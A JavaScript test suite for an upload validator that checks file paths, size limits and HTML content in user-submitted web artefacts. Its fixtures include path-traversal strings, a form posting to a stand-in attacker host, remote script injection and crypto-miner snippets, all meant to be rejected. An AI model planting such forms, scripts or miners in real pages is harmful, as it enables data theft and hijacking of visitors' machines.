import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  extensionOf, normaliseFilePath, mimeTypeFor, isBinaryPath, prepareFile, prepareFiles,
  assertWithinTotals, collectIncomingFiles,
} from '../src/artefact-content.js';
import {
  MAX_FILE_BYTES, MAX_TOTAL_BYTES, MAX_FILES, MAX_PATH_DEPTH, MAX_PATH_LENGTH, INDEX_FILE, CDN_ALLOWLIST,
} from '../src/artefact-config.js';
import {
  InvalidInputError, InvalidPathError, DisallowedExtensionError, LimitExceededError, ForbiddenContentError,
} from '../src/artefact-errors.js';

const MINIMAL_HTML = '<!doctype html><title>x</title><canvas id=c></canvas><script>1+1</script>';
const ILLEGAL_PATHS = [
  '../secret.html', 'a/../../b.html', '/etc/passwd.txt', 'a//b.html', 'a\\b.html', '.hidden.html',
  'dir/.env.txt', '%2e%2e/x.html', 'a b.html', 'x\0.html', '', 'a/./b.html', 'foo..bar.html',
];

test('extensionOf: lowercases and handles missing extension', () => {
  assert.equal(extensionOf('a/B.HTML'), 'html');
  assert.equal(extensionOf('Makefile'), '');
});

test('normaliseFilePath: accepts normal nested paths', () => {
  for (const good of ['index.html', 'js/game.js', 'assets/img/tex_1.png', 'a/b/c/d.css']) {
    assert.equal(normaliseFilePath(good), good, `should accept ${good}`);
  }
});

for (const bad of ILLEGAL_PATHS) {
  test(`normaliseFilePath: rejects illegal path ${JSON.stringify(bad)}`, () => {
    assert.throws(() => normaliseFilePath(bad), error => {
      console.log(`  -> ${error.name}: ${error.message}`);
      return error instanceof InvalidPathError || error instanceof DisallowedExtensionError;
    });
  });
}

test('normaliseFilePath: rejects non-strings, overlong and too deep paths', () => {
  assert.throws(() => normaliseFilePath(null), InvalidPathError);
  assert.throws(() => normaliseFilePath(42), InvalidPathError);
  assert.throws(() => normaliseFilePath(`${'a'.repeat(MAX_PATH_LENGTH)}.html`), /longer than/);
  const tooDeep = `${Array(MAX_PATH_DEPTH).fill('d').join('/')}/f.html`;
  assert.throws(() => normaliseFilePath(tooDeep), /deeper than/);
});

test('normaliseFilePath: rejects extensions outside the allowlist with a specific error', () => {
  for (const name of ['evil.php', 'run.sh', 'a.exe', 'noext', 'x.html.bak', 'page.htm']) {
    assert.throws(() => normaliseFilePath(name), error => {
      console.log(`  -> ${error.name}: ${error.message}`);
      return error instanceof DisallowedExtensionError && error.code === 'disallowed_extension';
    }, name);
  }
});

test('mimeTypeFor / isBinaryPath: map extensions to mime and binary flag', () => {
  assert.equal(mimeTypeFor('x.html'), 'text/html; charset=utf-8');
  assert.equal(mimeTypeFor('x.JS'), 'text/javascript; charset=utf-8');
  assert.equal(mimeTypeFor('x.wasm'), 'application/wasm');
  assert.equal(isBinaryPath('x.png'), true);
  assert.equal(isBinaryPath('x.css'), false);
});

test('prepareFile: text becomes utf8 buffer, binary is base64-decoded', () => {
  assert.equal(prepareFile('index.html', MINIMAL_HTML).toString('utf8'), MINIMAL_HTML);
  const pngHeader = Buffer.from([0x89, 0x50, 0x4e, 0x47]);
  assert.deepEqual(prepareFile('a.png', pngHeader.toString('base64')), pngHeader);
});

test('prepareFile: rejects non-string content and bad base64', () => {
  assert.throws(() => prepareFile('index.html', 42), InvalidInputError);
  assert.throws(() => prepareFile('a.png', 'not base64 !!!'), /base64/);
});

test('prepareFile: enforces the per-file size limit exactly at the boundary', () => {
  const atLimit = 'a'.repeat(MAX_FILE_BYTES);
  assert.equal(prepareFile('big.txt', atLimit).length, MAX_FILE_BYTES);
  assert.throws(() => prepareFile('big.txt', `${atLimit}a`), error => {
    console.log(`  -> ${error.name}: ${error.message}`);
    return error instanceof LimitExceededError;
  });
});

test('prepareFile: size limit counts bytes not characters', () => {
  const multibyte = '€'.repeat(Math.floor(MAX_FILE_BYTES / 3) + 1);   // 3 bytes each
  assert.throws(() => prepareFile('big.txt', multibyte), LimitExceededError);
});

const FORBIDDEN_SAMPLES = {
  'password input': '<form><input type="password" name=p></form>',
  'password input (single quotes, spacing)': "<input  name=x type = 'Password'>",
  'external form action': '<form action="https://evil.example/collect"><input name=q></form>',
  'protocol-relative form action': '<form method=post action=//evil.example/x></form>',
  'meta refresh': '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  'crypto miner (coinhive)': '<script>new CoinHive.Anonymous("k").start()</script>',
  'crypto miner (stratum)': '<script>const pool="stratum+tcp://pool:3333"</script>',
  'external script': '<script src="https://evil.example/x.js"></script>',
  'external script (protocol-relative)': '<script src=//evil.example/x.js></script>',
  'external stylesheet': '<link rel="stylesheet" href="http://evil.example/x.css">',
};

for (const [label, html] of Object.entries(FORBIDDEN_SAMPLES)) {
  test(`prepareFile: rejects ${label}`, () => {
    assert.throws(() => prepareFile(INDEX_FILE, html), error => {
      console.log(`  -> ${error.name}: ${error.message}`);
      return error instanceof ForbiddenContentError && error.code === 'forbidden_content';
    });
  });
}

test('prepareFile: allows scripts and styles from every allowlisted CDN, relative forms and plain links', () => {
  for (const host of CDN_ALLOWLIST) {
    assert.doesNotThrow(() => prepareFile(INDEX_FILE, `<script src="https://${host}/npm/three@0.160/build/three.module.js"></script>`), host);
  }
  assert.doesNotThrow(() => prepareFile(INDEX_FILE, '<form action="local.html"><input name=q></form>'));
  assert.doesNotThrow(() => prepareFile(INDEX_FILE, '<a href="https://example.org">link</a><script src="js/app.js"></script>'));
});

test('prepareFile: content rules also apply to js/svg files, not to binary data', () => {
  assert.throws(() => prepareFile('app.js', 'const m = "cryptonight"'), ForbiddenContentError);
  assert.doesNotThrow(() => prepareFile('a.png', Buffer.from('<input type=password>').toString('base64')));
});

test('prepareFiles: validates a whole map and names the offending file', () => {
  const prepared = prepareFiles({ [INDEX_FILE]: MINIMAL_HTML, 'js/a.js': 'let a=1' });
  assert.deepEqual([...prepared.keys()], [INDEX_FILE, 'js/a.js']);
  assert.throws(() => prepareFiles({ [INDEX_FILE]: MINIMAL_HTML, '../x.js': 'x' }), InvalidPathError);
  assert.throws(() => prepareFiles(['array']), InvalidInputError);
  assert.throws(() => prepareFiles(null), InvalidInputError);
});

test('assertWithinTotals: requires index.html', () => {
  assert.throws(() => assertWithinTotals(new Map([['a.js', 1]])), /needs a index\.html entry file/);
  assert.doesNotThrow(() => assertWithinTotals(new Map([[INDEX_FILE, 1]])));
});

test('assertWithinTotals: enforces file count and total size limits at the boundary', () => {
  const sizes = new Map([[INDEX_FILE, 1]]);
  for (let i = 1; i < MAX_FILES; i++) sizes.set(`f${i}.txt`, 1);
  assert.equal(sizes.size, MAX_FILES);
  assert.doesNotThrow(() => assertWithinTotals(sizes));
  sizes.set('one-too-many.txt', 1);
  assert.throws(() => assertWithinTotals(sizes), /file limit/);

  assert.doesNotThrow(() => assertWithinTotals(new Map([[INDEX_FILE, MAX_TOTAL_BYTES]])));
  assert.throws(() => assertWithinTotals(new Map([[INDEX_FILE, MAX_TOTAL_BYTES], ['b.txt', 1]])), LimitExceededError);
});

test('collectIncomingFiles: merges html shorthand with files and rejects ambiguity or bad shapes', () => {
  assert.deepEqual(collectIncomingFiles({ html: 'H', files: { 'a.js': 'A' } }), { [INDEX_FILE]: 'H', 'a.js': 'A' });
  assert.deepEqual(collectIncomingFiles({ files: { [INDEX_FILE]: 'H' } }), { [INDEX_FILE]: 'H' });
  assert.deepEqual(collectIncomingFiles({}), {});
  assert.throws(() => collectIncomingFiles({ html: 'H', files: { [INDEX_FILE]: 'X' } }), /not both/);
  assert.throws(() => collectIncomingFiles({ files: 'string' }), InvalidInputError);
  assert.throws(() => collectIncomingFiles({ files: ['a'] }), InvalidInputError);
});
